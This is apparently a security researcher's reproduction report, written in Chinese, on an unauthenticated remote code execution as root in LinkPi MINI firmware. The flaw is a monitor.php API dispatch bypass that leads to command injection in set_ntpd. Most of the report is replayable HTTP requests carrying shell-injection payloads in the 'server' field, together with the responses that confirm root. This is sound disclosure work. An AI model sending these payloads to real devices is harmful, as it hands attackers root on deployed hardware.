# VULN-monitor-api-auth-bypass-rce —— LinkPi MINI 20260930 `monitor.php` 未认证 API 派发绕过（省略 `verify`/`login` 参数 → 任意 `Link\Api` 方法 → `System::set_ntpd` root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi MINI（HiSilicon HI3516CV610，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:2ef676263a0810695bf1abf93047b45ce28a7f54bf4f46be5b46575f6d16c15f`）
- 组件：Web 根 `/link/webflex/link/monitor.php` + `/link/webflex/link/verify.php`
- 根因：
  - `monitor.php` 直接按 `class`/`func` 参数实例化 `Link\Api\<class>::<func>`；当请求不带 `verify`/`login` 参数时，`link_verify()` 不执行，绕过了同一路由 `/link/<Class>/<func>` 的鉴权。
  - `Link\Api\System::set_ntpd()` 把 `server` 等参数拼入 shell 命令 `exec(...)`，未转义。
- 触发：未认证 `POST /link/monitor.php?class=System&func=set_ntpd`，参数含 `; <cmd> ;`；同一方法经正常路由无凭据时返回 401（对照）。
- 可观察现象（实测）：
  - 对照：`/link/System/set_ntpd` 无凭据 → 401 `认证失败`；`/config/rce.txt` 触发前 404。
  - 触发：`monitor.php` 派发返回 200 `执行完成`；`GET /config/rce.txt` 返回 `uid=0(root)`。
  - 容器内 `/proc/net/tcp` 显示非回环来源 192.168.65.1。
- 证据：`evidence/VULN-monitor-api-auth-bypass-rce.pcap`（90 帧，sha256 `29411fae5f939dfbe1845dd0cdc7f2beb67292687ccf596db3131a907af88a74`）、`poc/VULN-monitor-api-auth-bypass-rce.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的配置：无（`php=true`、`nginx=true`）。触发条件：访问 Web 端口 80；`monitor.php` 在 web root，nginx `location ~\.php$` 可达。
- 同类面（同一根因，未单独当新条目）：`System::set_sys_date()`（`exec("/link/bin/rtc -s time " . $time1 . " '" . $time2 . "'")`，`$time1` 来自 `sysDate`）可经同一 `monitor.php` 绕过调用；其余 `Link\Api\*` 方法（`set_network`、`mountDisk`、`Disk`/`Record`/`Stream` 等）同样因缺 `verify/login` 绕过 `link_verify()`。
- `Link\Api\Local::*` 另有 `REMOTE_ADDR == 127.0.0.1` 限制（本实验室来源 192.168.65.1 会被拒，未绕过）。
- 不覆盖：`set_sys_date` 的独立实测、其他 `Link\Api` 方法逐条影响评估。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-mini-20260930.zip`（61,584,443 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/HI3516CV610/rootfs/rootfs-mini-20260930.zip`，
  Last-Modified 2026-10-10）
  - zip sha256：`9a2dbeab3fc7876ae4b152a8e6fbae49ade0c923e8c6f44f0eb218fe08580c05`
  - `rootfs.ubifs`（UBI 镜像，73,793,536 字节，卷号 119611130）sha256：`a1303a4506966d68ee98caaa8a2b6d244b097830b2828f7ff33d0a838adb6d9b`
  - 解包：`ubireader_extract_files -o extracted/rootfs unz/rootfs.ubifs`（ubi_reader 0.8.16，Python venv）；
    `tools/fix_perms.py` 按 UBIFS inode mode 还原权限位（dirs=286, files=1717, exec=794, links=1557；
    ubireader 在非 root 下提取为 0644）；`var/run/crond.reboot` 原 inode 000，chmod 644 供 docker build 读取。
  - Web 文件核对：`/link/webflex` 与 ENC1 / ENC1V3 20260930 逐字节一致（`diff -rq` 仅 ENC1V3 多一个 `mixer/` 目录）；
    `link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。
    `/link/shell` 与 ENC1V3 一致，仅 `init/chip.sh`（HI3516CV610 初始化）、新增 `uvc.sh` 及厂商残留的 `.swp` 文件不同。
    `/usr/nginx/conf` 与 ENC1V3 逐字节一致。
- **镜像**：`linkpi-mini:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:2ef676263a0810695bf1abf93047b45ce28a7f54bf4f46be5b46575f6d16c15f`
  - `FROM scratch`，根为厂商 UBIFS rootfs 原样；ARM32 EABI5（musl，`/lib/ld-musl-arm.so.1`）用 `qemu-arm-static` 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（静态链接，不需要 LD_LIBRARY_PATH）；
    `/usr/nginx/sbin/nginx -p /usr/nginx`。
  - 实测：nginx/1.22.1 + nginx-http-flv-module **1.2.4**（stat XML 内 `<nginx_http_flv_version>1.2.4</...>`），
    `X-Powered-By: PHP/7.3.29`（比 ENC1V3 的 PHP 8.0.28 更旧），php-fpm 以 root（`-R`）运行。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **与 ENC1 / ENC1V3 的差异**（迁移对照用）：
  1. 芯片 HI3516CV610（ENC1 为 HI3520DV400，ENC1V3 为 SS524V100）；rootfs 为 UBIFS；
  2. `/link/webflex`（全部 PHP）与 ENC1 / ENC1V3 字节一致 → Web 层条目的根因原样存在；
  3. **BusyBox v1.34.1**（ENC1 1.20.2；ENC1V3 1.31.1），`tar` 拒绝 symlink 成员；
  4. **PHP 7.3.29**（ENC1 / ENC1V3 为 8.0.28）且构建**缺 `uniqid()`**——`lph_login` 端点 fatal（500）；
  5. **没有 `/link/bin/Monitor`**（app.sh 的 `mk_mon_monitor` 在 HI3516CV610 上也返回空）→ `/RPC6`(7020) 无后端；
  6. `/etc/group` 里 gid 0 同时被命名为 `audio`（`audio:x:0:audio` 排在 root 之后），BusyBox `id` 显示
     `gid=0(audio) groups=0(audio)`（不是 gid 变了，是名字查找取到了 audio）；
  7. `service.json`：ndi/sls/frp/trans=false（ENC1V3 的 ndi/sls/frp 为 true）；无 PTZ/IT6630/Scriptor/mqtt/sls/gdb；
     新增 `uvc.sh`、`misc/capture.json`、`trans.json`。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_mini_20260930 linkpi-mini:20260930
PORT=$(docker port linkpi_mini_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-monitor-api-auth-bypass-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-monitor-api-auth-bypass-rce \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /config/rce.txt` | 404 | 153 |
| 30 | `POST /link/System/set_ntpd` | 401 |  |
| 44 | `POST /link/monitor.php?class=System&func=set_ntpd` | 200 |  |
| 57 | `GET /config/rce.txt` | 200 | 41 |
| 70 | `POST /link/monitor.php?class=System&func=set_ntpd` | 200 |  |
| 83 | `GET /config/rce_src.txt` | 200 | 3000 |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：`GET /dashboard.php` → 302

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-e712cbd5b3008387eb9bce2d
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=68d6fd2a7abe0e0194a12a8f6f5562dc; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /config/rce.txt` → 404

```http
GET /config/rce.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-e712cbd5b3008387eb9bce2d
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：对照：正常受保护路由 `POST /link/System/set_ntpd` → 401（需要 Digest/会话）

```http
POST /link/System/set_ntpd HTTP/1.1
Accept-Encoding: identity
Content-Length: 30
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-e712cbd5b3008387eb9bce2d
Connection: close

{"server": "x", "sync": false}
```

**关键响应**：

```http
HTTP/1.1 401 Unauthorized
Content-Type: text/html; charset=UTF-8
```

### 第 4 步：触发：未认证 `POST /link/monitor.php?class=System&func=set_ntpd`，`server` 注入到 `exec()` → 200 `success`

```http
POST /link/monitor.php?class=System&func=set_ntpd HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-e712cbd5b3008387eb9bce2d
Connection: close

{"server": "127.0.0.1; id > /link/config/rce.txt; #", "sync": true}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=0b40716e4eb43f6b3bf690837ec3da5f; path=/

{
    "data": "",
    "status": "success",
    "msg": "执行完成"
}
```

### 第 5 步：读回：`GET /config/rce.txt` → `uid=0(root)`

```http
GET /config/rce.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-e712cbd5b3008387eb9bce2d
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(audio) groups=0(audio)
```

### 第 6 步：来源：同一入口再写 `/proc/net/tcp` 到 `rce_src.txt`

```http
POST /link/monitor.php?class=System&func=set_ntpd HTTP/1.1
Accept-Encoding: identity
Content-Length: 86
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-e712cbd5b3008387eb9bce2d
Connection: close

{"server": "127.0.0.1; cat /proc/net/tcp > /link/config/rce_src.txt; #", "sync": true}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=3bada3125b5da7b93102dc72eec5fcab; path=/

{
    "data": "",
    "status": "success",
    "msg": "执行完成"
}
```

### 第 7 步：读回：`GET /config/rce_src.txt`

```http
GET /config/rce_src.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-e712cbd5b3008387eb9bce2d
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
  10: 0100007F:C7D4 0100007F:2328 01 00000000:00000000 00:00000000 00000000     0        0 452479710 2 000000001b2cd0ea 20 0 0 10 -1
  12: 0100007F:2328 0100007F:C7D4 01 00000000:00000008 00:00000000 00000000     0        0…
```

## 5. 判定依据（证据）

- `evidence/VULN-monitor-api-auth-bypass-rce.pcap`：**90 帧**；sha256 `29411fae5f939dfbe1845dd0cdc7f2beb67292687ccf596db3131a907af88a74`
- nonce：`RV-e712cbd5b3008387eb9bce2d`（MANIFEST 同名；PCAP 原始字节出现 **7** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57127`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php redirects to login (session gate exists): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /config/rce.txt is 404 before trigger: HTTP 404` |
| PASS | `control: intended route /link/System/set_ntpd without credentials is rejected: HTTP 401 body[:80]=''` |
| PASS | `trigger: POST /link/monitor.php?class=System&func=set_ntpd accepted unauthenticated: HTTP 200 body[:120]='{\n    "data": "",\n    "status": "success",\n    "msg": "执行完成"\n}'` |
| PASS | `readback: GET /config/rce.txt shows command output as root: HTTP 200 body='uid=0(root) gid=0(audio) groups=0(audio)'` |
| PASS | `source: request arrives from non-loopback client (container /proc/net/tcp): HTTP 200/200 established on :80 -> [('172.17.0.5', 80, '192.168.65.1', 64878)]` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 其他 API 方法的逐条整理。
- `Local` 类的 127.0.0.1 限制绕过。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-monitor-api-auth-bypass-rce.md`
